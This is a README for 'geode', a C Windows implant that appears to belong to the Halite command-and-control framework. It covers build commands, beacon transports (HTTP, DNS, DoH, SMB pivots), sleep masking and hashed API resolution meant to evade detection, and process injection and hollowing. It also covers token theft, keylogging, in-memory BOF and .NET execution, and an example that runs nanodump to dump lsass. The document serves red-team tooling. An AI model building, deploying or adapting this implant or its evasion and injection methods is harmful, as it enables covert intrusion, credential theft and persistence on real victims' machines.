# geode implant

Pure-C Windows beacon. Polls the server over HTTP, raw TCP or DNS
(build-time choice), executes dispatched tasks, and reports results on the
next check-in. Check-ins and responses are binary Halite TLV frames
(`src/wire.{c,h}`, byte-pinned against the server's `wire.cr` by the spec
suite) — no JSON or base64 on the wire. No runtime dependencies beyond the
Windows API (ws2_32, advapi32, iphlpapi, gdi32; GDI+ for screenshots is
resolved at runtime).

Builds as a statically linked `exe` or a relocation-free position-independent
blob (`bin`) for manual-map / reflective loaders — see [PIC blob](#pic-blob).
Loader templates (ps1/hta/…) are stored server-side and rendered around the
blob at download/hosting time (docs/protocol.md "Loaders").

## Build

Cross-compiles from Linux with mingw-w64 (tested with GCC 16.2, x86_64):

```sh
make            # produces build/geode.exe (CRT-free: -nostdlib, system DLLs only)
make pic        # produces build/geode.bin (raw PIC blob, x64 only)
make blobtest   # build/test/tools/blobtest.exe (reflective-loader harness)
make bof_sample # build/bof_sample.obj (BOF authoring sample — see BOFs)
make boftest    # build/boftest.exe (standalone BOF loader harness)
make clean
```

Transport and sleep primitive are baked in with the same `-D` mechanism the
payload builder uses (defaults in parentheses):

```
-DHALITE_TRANSPORT='"http"'|'"tcp"'|'"dns"'|'"doh"'|'"smb"'   (http)
-DHALITE_PIPE_PATH='"\\.\pipe\name"'             (SMB child endpoint)
-DHALITE_HTTPS                          (http: listener carried a certificate)
-DHALITE_SLEEP_TECH='"win32"'|'"nt"'|'"sys"'|'"ekko"'|'"zilean"'|'"foliage"'   (win32)
-DHALITE_SLEEP_MASK='"none"'|'"xor"'|'"rc4"'|'"aes"'|'"chacha20"'|'"salsa20"'   (none)
-DHALITE_DEBUG                        (debug logging to the console)
```

- `http` — one plain HTTP/1.1 connection per check-in (ws2_32); with
  `-DHALITE_HTTPS` the same shaped request rides WinHTTP over TLS instead
  (the listener carried a certificate — validation off, see
  docs/protocol.md "HTTPS listeners").
- `tcp` — one raw TCP connection per check-in, Halite frames verbatim with no
  HTTP framing (the agent key rides in-frame); needs a `tcp` listener.
- `dns` — beacon hidden in chunked TXT queries against the listener's
  `dns_domain`; needs a DNS listener on the server side.
- `doh` — the same chunked DNS envelope exchange carried by WinHTTP POSTs
  (RFC 8484) to the listener's `doh_url`; needs a DoH listener on the
  server side. `-DHALITE_DOH_URL='"https://…"'` + `-DHALITE_DNS_DOMAIN=…`.
- `smb` — pivot-only child using a Windows named pipe to a parent implant;
  supports local and remote UNC pipe paths and never falls back to HTTP.
- `win32` — `Sleep()`; `nt` — `NtDelayExecution` (ntdll); `sys` —
  `RtlGenSystemSleep`/`SystemSleepEx` (advapi32).
- `ekko`/`zilean`/`foliage` — ROP sleep techniques (ports of Havoc's
  TimerObf/FoliageObf and Cracked5pider's Ekko): the wait moves off the
  beacon thread onto a delivery thread (timer queue / registered wait /
  user APCs) and runs through forged `NtContinue` chains. x64 only — an
  x86 build falls back to the win32 wait.
- `HALITE_SLEEP_MASK` — orthogonal mask axis: `xor` (single-byte), `rc4`
  (`SystemFunction032`), `aes` (AES-256-CTR, tiny runtime-generated S-box),
  `chacha20` (RFC 8439) or `salsa20` (256-bit key) encrypt the WHOLE
  implant image in memory around the wait, so a memory dump taken during
  the sleep shows an opaque blob. Every mode uses a fresh random key per
  sleep. `win32`/`nt`/`sys` wrap the wait in the mask engine (sleep_mask.c);
  the ROP techniques carry their own in-chain cipher of the same mode
  (sleep_cipher.c: `rc4` is the external SystemFunction032, the rest run
  an in-image cipher pass with an exclusion hole around the cipher's own
  code). Masking is skipped while a pivot listener or keylog session is
  running (their threads execute image code). The ciphers are verified
  against external vectors by `server/spec/sleep_cipher_spec.cr`, which
  compiles and runs `implant/tools/ciphertest.c` natively.

## Usage

```
geode.exe [host] [port] [agent_id] [agent_key] [payload_id] [kill_epoch]
```

- `host` — server hostname/IP (default `127.0.0.1`)
- `port` — server port (default `3000`)
- `agent_id` / `agent_key` — an already-registered agent; skips registration
- `payload_id` — a server-built payload's id; the FIRST check-in sends it
  (plus the collected identity) and the server answers with a fresh
  `agent_id`/`agent_key`, kept in memory from then on
- `kill_epoch` — UTC epoch seconds the implant exits at (overrides a baked
  `HALITE_KILL_EPOCH`; `0` clears it). Handy for manual kill-date testing
  without a rebuild: `geode.exe 127.0.0.1 3000 "" "" 42 $(date -d '1 minute' +%s)`

A server-built payload needs no arguments at all: everything is baked in.
Nothing environment-variable related is read — configuration comes only from
`-D` defines and the command line.

Examples:

```sh
geode.exe                                  # server-built payload: registers itself
geode.exe 10.0.0.5 3000 9f2c1a... 4b7e...  # pre-registered agent
geode.exe 10.0.0.5 3000 "" "" 42           # register against payload id 42
```

## Server-built payloads

The server compiles the implant itself (`POST
/api/v1/listeners/:id/payloads`, see the server README — payloads are
generated via listeners, which also supply the callback host/port). It runs
plain `make` against this tree, parameterized for the purpose (`BUILD`, `OUT`
/ `PIC_OUT`, `EXTRA_CPPFLAGS`), and bakes the config in with `-D` defines:
`-DHALITE_HOST=… -DHALITE_PORT=… -DHALITE_PAYLOAD_ID=… -DHALITE_SLEEP=…
-DHALITE_JITTER=…`, plus `-DHALITE_TRANSPORT=…` / `-DHALITE_SLEEP_TECH=…` /
`-DHALITE_KILL_EPOCH=…` / `-DHALITE_DEBUG` when the payload asks for them.
Command-line arguments still override anything baked in. No agent name/key
is baked in: the agent record is created when the implant first checks in
with its payload id.

Two artifact shapes come out of the same source tree:

- `exe` — CRT-free executable (x64 or x86; kernel32/ws2_32/... imports only,
  everything else resolved at runtime through the api table).
- `bin` — the raw PIC blob below (x64 only; the `.bin` *is* the artifact,
  no wrapper).

The server-side loader templates (ps1/hta/…, `server/src/loaders.cr`) render
around the blob at download/hosting time; their reflective engine implements
exactly the contract below.

## Behavior

- Beacon cycle: check-in → execute tasks → sleep `sleep ± jitter%`
  (interval is server-controlled; a `sleep` task overrides it locally).
- Results are only dropped after a check-in carrying them is acknowledged,
  so a flaky link does not lose task output.
- `kill` task: sends one final result-carrying check-in, then exits.
- Kill date (`HALITE_KILL_EPOCH`, baked from the payload's `kill_date`): the
  UTC wall clock is checked at startup and at the top of every beacon cycle;
  once it reaches the epoch the implant exits cleanly — no farewell
  check-in, matching Cobalt Strike's kill-date behavior. `0` (the default)
  disables the check; the command line can override it (see Usage).
- Console output: neither build links a CRT, so the exe's fatal/usage
  messages and every `-DHALITE_DEBUG` line go through msvcrt's `printf`,
  resolved lazily with `LoadLibraryA`/`GetProcAddress` (falling back to
  `OutputDebugStringA` when msvcrt is unavailable). Debug builds also
  mirror every `geode [Nms]: ...` line to `OutputDebugStringA`, so
  Sysinternals DebugView shows them whether the implant runs from a
  terminal or as a manually mapped PIC blob.

## Task types

See `../docs/protocol.md` for the authoritative wire contract. Supported:
`sysinfo`, `shell`, `powershell`, `exec`, `dir`, `enum_dir`, `type`,
`download`, `upload`, `ps`, `privs`, `cd`, `screenshot`, `spawn`,
`spawnas`, `sleep`, `kill`, `inject`, `killproc`, `del`, `keylog`,
`pivot`, `bof`, `dotnet`, `token`.

`inject` manual-maps a `bin` PIC blob into a process — the same loader
contract `tools/blobtest.c` demonstrates (parse PE headers, relocate,
ship it). Methods: `createremotethread` (CreateRemoteThread of the
mapped blob), `apc` (QueueUserAPC on a target thread), `processhollowing`
(suspended clone of the referenced pid's image, hollowed + resumed),
`threadhijack` (suspend a thread, run the blob there, restore its
context). The blob rides with the task (`TK_DATA`).

`pivot tcp <port> [bind]` opens the original TCP relay listener;
`pivot smb <local-pipe> [--allow-all]` opens a named-pipe relay listener
(`src/pivot.c` and `src/smb.c`). A child built for the corresponding transport
exchanges complete check-in frames through this implant's session (see
`../docs/protocol.md` "Pivoting"). SMB children are pivot-only and support
local or remote UNC pipe paths.

`bof` loads a COFF object file (BOF) in memory and runs its `go` entry
point (`src/bof.c`, compiled into both the exe and the PIC blob) — see
[BOFs](#bofs) below.

`dotnet` runs a stored/uploaded .NET executable (`src/dotnet.c`) in one
of two explicit modes — `inline` hosts .NET Framework 4.x assemblies in
the implant process via mscoree, `subproc` spawns the executable as a
normal process — see [Dotnet](#dotnet) below.

`token` is the token vault (`src/token.c`): `steal` duplicates a process
token into a fixed 16-slot table, `impersonate <slot>` puts one on the
beacon thread (SetThreadToken), `restore` reverts and `list` shows the
table led by a `current:` line naming the token in use; spawns re-apply
an active impersonation — see [Token vault](../docs/protocol.md#token-vault).

Notes:

- `shell`/`powershell` output is decoded from the OEM codepage to UTF-8.
  `exec` output is passed through byte-for-byte (modern tools often emit
  UTF-8 already).
- stdout/stderr are capped at 1 MiB per stream (`...[truncated]` marker);
  file payloads at 4 MiB; a running task is killed after 120 s (except
  inline `dotnet` tasks, which run to completion on the beacon thread).
- `sysinfo` also collects a structured identity block (a `CI_OS_INFO` TLV
  record) that is attached to subsequent check-ins (the server records it on
  the agent).

## PIC blob

`make pic` produces `build/geode.bin` (~50 KB): a manual-map-ready PE image
for reflective loaders. The same sources compile with `-DHALITE_PIC -fPIC`
and link `-nostdlib` with `pic_main` as the entry, through the layout in
`tools/geode.ld` — that keeps `.text`, `.data`, `.rdata`, `.bss` (zero-filled,
no file data) and `.reloc`, and discards the `.edata`/`.pdata`/`.xdata`/
`.idata` remnants of a PE link. The exe build links `-nostdlib` the same way
(`exe_entry` is its PE entry), so neither artifact carries a CRT.
`tools/binify.c` then applies every relocation at image base 0, zeroes the
header `ImageBase` (so a standard loader's `delta = loadBase - ImageBase`
reduces to plain `loadBase`), and keeps `.reloc` as the fixup list.

Imports are resolved at runtime with no plaintext name surface: `pic_api.c`
walks `PEB → Ldr → InMemoryOrderModuleList` and matches each module's export
directory by **salted ROR13-64 hash** (rotate, then xor; case-insensitive
for module names), filling one typed function-pointer table shared with the
exe build. The single source of truth for names is `src/api_names.def` (an
X-macro list): the exe build expands it into a plaintext `GetProcAddress`
table, and the build-time generator `tools/mkhash.c` expands the same list
into the PIC build's generated hash constants (`$(BUILD)/gen/pic_hash.h`).
`HALITE_HASH_SALT` (a fresh random value per server-side build, passed by
`server/src/builder.cr`) seeds the hash and the XOR key, so no two blobs
share a signature surface; runtime strings outside the table (optional
module names, GDI+ entry points, `printf`) are XOR-encoded in the blob and
decoded onto the stack at the point of use. Allocation and string formatting
are self-implemented (`pic_alloc.c`, `pic_fmt.c`, `pic_mem.c`) — both builds
define `HALITE_NO_CRT`, so nothing ever routes through a runtime CRT malloc.

**Loader contract** (normative; mirrored in `docs/protocol.md`):

1. Map the blob's sections at their `VirtualAddress` offsets from a
   zero-filled allocation of `SizeOfImage` (`.bss` and section padding must
   read as zero; `.bss` has `SizeOfRawData == 0`).
2. Apply `.reloc` with the textbook `delta = loadBase - ImageBase` formula
   (DIR32/DIR64; `ImageBase` is zero, so `delta == loadBase`). Pointers
   baked into `.data`/`.rdata` are load-base offsets after this step.
3. Call `AddressOfEntryPoint` (`pic_main`). It resolves imports, spawns the
   beacon on its **own** thread, and returns — the caller's stack and
   apartment assumptions are never touched.

`make blobtest` builds `tools/blobtest.c`, a minimal reflective-loader
harness implementing exactly that contract, for verifying a blob on Windows:

```sh
make blobtest
blobtest.exe build/geode.bin 15   # map, relocate, call entry, beacon 15 s
```

x64 only — the blob is a single-architecture artifact and the server rejects
`bin` + x86.

## BOFs

A BOF is a raw x64 COFF object file (no MZ/PE header) the implant loads
into memory and runs in place; the wire task is `bof` (code 22) and the
authoring header is `src/bof.h`. The ABI is the **Cobalt Strike one** —
stock CS BOFs (e.g. the trustedsec/CS-Situational-Awareness-BOF
collection) run as-is. The full contract — datap blob layout, loader
semantics, import-resolution rules, server-side storage and REST
endpoints — lives in `../docs/protocol.md` "BOFs"; the short version:

```c
#include "bof.h"   /* or the stock beacon.h - same shims, same entry */

void go(char *Buffer, unsigned int Length);
```

Compile it the way an author would (object file, no link step):

```sh
make bof_sample    # builds the sample: build/bof_sample.obj
# or your own (from the implant/ directory):
x86_64-w64-mingw32-gcc -c -std=c11 -Isrc my_bof.c -o my_bof.obj
```

`Buffer` is the task's args list packed into the CS datap blob — a flat
`bof_pack` field sequence, **no count prefix**, plus one NUL terminator
byte after the last field. Each argument carries one field whose layout
its format char selects (`z` = `[int32 len][len bytes, NUL included]` —
the default, `Z` = the same in UTF-16LE with a double NUL, `b` = the same
with raw bytes, `i` = a raw int32, `s` = a raw int16; the loader's
`BeaconDataExtract` walks the length-prefixed fields,
`BeaconDataInt`/`Short` read the raw ones). The schema rides the task's
`TK_PATH` slot; bare `bof` command-bar arguments are all string fields,
and `i:`/`s:`/`Z:`/`b:` token prefixes select the typed layouts (see
docs/protocol.md "Typed arguments"). The loader provides the
Beacon API subset: the datap API, the format API (`BeaconFormat*`,
backed by the PIC heap) and the output API (`BeaconOutput` /
`BeaconPrintf` → task stdout). Imports resolve three ways: the fixed
table (`Sleep` / `VirtualAlloc` / `VirtualFree` / `GetTickCount64`),
the CS `MODULE$Function` convention (`KERNEL32$GetCurrentProcess`,
`MSVCRT$calloc`, `SECUR32$GetUserNameExA`, ... → the named DLL via
`GetProcAddress`), and a last-resort scan of the common system modules
for bare WinAPI names; mingw's `__imp_` (dllimport) decoration is
stripped and relocated through materialized IAT slots.

Verify an object before uploading it with the standalone harness
(`tools/boftest.c`, same loader logic as `src/bof.c`, output to stdout):

```sh
make boftest bof_sample
./build/boftest.exe build/bof_sample.obj "first_arg" "arg with space"
./build/boftest.exe whoami.x64.o   # any stock CS BOF works too
# typed args use the client's token prefixes (i:/s:/Z:/b:/z:, "--"
# escapes a value that starts with one):
./build/boftest.exe nanodump.obj i:1234 "C:\Temp\lsass.dmp" i:0 i:65536 ...
```

Then upload it through the client's BOFs tab (or `POST /api/v1/bofs`) and
run it with `bof <name-or-id> [args...]` in the command bar.

## Dotnet

The `dotnet` task (code 23) runs an uploaded .NET executable; the wire
contract, storage table and REST endpoints live in
`../docs/protocol.md` "Dotnet"; the short version:

- `dotnet subproc <name[@version]-or-id> [args...]` — the file is written to
  `%TEMP%` and spawned as a normal process (`src/dotnet.c` routes through
  the shared `run_captured` runner): any launchable exe works (Framework,
  single-file modern .NET, native), output is OEM-decoded, the 120 s
  timeout applies.
- `dotnet inline <name[@version]-or-id> [args...]` — the .NET **Framework 4.x**
  CLR is hosted in the implant process via mscoree
  (`CorBindToRuntimeEx` + the classic `ICorRuntimeHost`, loaded once and
  reused — the Framework CLR can't be unloaded short of process exit;
  the classic host is used on purpose because the v4 `ICLRRuntimeHost`
  only offers `ExecuteInDefaultAppDomain`, which needs a path to *some*
  assembly). The mode is **pure C end to end** — no helper assembly, no
  C# — and **nothing is written to disk**: per task, a fresh AppDomain
  (`CreateDomain`) drives typed COM vtable calls against the mscorlib
  interop layouts (`_AppDomain::Load_3(byte[])` of the target image — a
  `VT_ARRAY|VT_UI1` SAFEARRAY, so no BSTR length limit applies — then
  `_Assembly::get_EntryPoint` / `_MethodInfo::get_ToString` to classify
  and adapt `Main()` / `Main(string)` / `Main(string[])`, void or int,
  and `_MethodInfo::Invoke_3` to run it; `UnloadDomain` reclaims the
  domain afterwards). `Console` output is captured through
  process-lifetime pipes bound with `SetStdHandle` *before* the first
  run (Console caches that binding on first use) and drained by
  per-task reader threads; the streams are OEM-decoded like every
  spawned task's. Inline runs synchronously on the beacon thread (no
  kill/timeout in v1), and the blob is PE-sniffed first: a non-managed
  file fails with "use subproc" guidance.

Uploads go through the client's Dotnet tab (or `POST /api/v1/dotnets`) —
same storage pattern as BOFs but **no size cap** (the effective limit is
the transport's: DNS check-ins cap responses around ~128 KiB, so big
files need http/tcp listeners).

## Transport notes (v1)

Plain HTTP — put a TLS terminator (reverse proxy, etc.) in front of the
server for encrypted transport. The implant sends one connection per
check-in and honors `Content-Length` when present. The raw-TCP transport
skips HTTP entirely: the frame goes over the wire verbatim, one connection
per check-in. The DNS transport hides the beacon in chunked TXT queries
(see `docs/protocol.md`). The DoH transport rides the same DNS envelope
exchange over WinHTTP POSTs to an RFC 8484 endpoint (`doh_url`); each
round is one DNS query datagram (ID 0) tagged with a per-exchange
`X-Halite-Exchange` correlation id, over http:// or https:// (WinHTTP
terminates TLS).